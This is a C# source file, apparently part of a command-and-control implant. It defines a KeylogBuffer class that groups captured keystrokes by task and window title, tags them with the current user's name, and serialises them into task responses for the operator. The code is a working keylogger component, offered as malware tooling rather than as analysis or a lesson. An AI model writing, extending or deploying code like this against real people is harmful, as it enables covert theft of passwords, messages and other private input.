using Agent.Models;
using System.Text;

namespace Agent.Managers
{
    /// <summary>
    /// Aggregates captured keystrokes per task session and window title.
    /// </summary>
    internal sealed class KeylogBuffer
    {
        private readonly object _lock = new();
        private Dictionary<string, Dictionary<string, Keylogs>> _sessions = new();

        public bool HasPending
        {
            get
            {
                lock (_lock)
                {
                    return _sessions.Count > 0;
                }
            }
        }

        public bool Add(string? windowTitle, string? taskId, string? key)
        {
            if (string.IsNullOrEmpty(taskId) || string.IsNullOrEmpty(key))
            {
                return false;
            }

            string title = windowTitle ?? string.Empty;
            lock (_lock)
            {
                if (!_sessions.TryGetValue(taskId, out Dictionary<string, Keylogs>? windows))
                {
                    windows = new Dictionary<string, Keylogs>();
                    _sessions[taskId] = windows;
                }

                if (!windows.TryGetValue(title, out Keylogs? keylog))
                {
                    keylog = new Keylogs
                    {
                        window_title = title,
                        user = Environment.UserName,
                        builder = new StringBuilder(),
                    };
                    windows[title] = keylog;
                }

                keylog.builder.Append(key);
            }

            return true;
        }

        public void DrainTo(List<string> destination)
        {
            Dictionary<string, Dictionary<string, Keylogs>>? snapshot = null;
            lock (_lock)
            {
                if (_sessions.Count > 0)
                {
                    snapshot = _sessions;
                    _sessions = new Dictionary<string, Dictionary<string, Keylogs>>();
                }
            }

            if (snapshot is null)
            {
                return;
            }

            foreach (var (taskId, windows) in snapshot)
            {
                var response = new KeyPressTaskResponse
                {
                    task_id = taskId,
                    keylogs = windows.Values.ToList(),
                };
                response.Prepare();
                destination.Add(response.ToJson());
            }
        }
    }
}
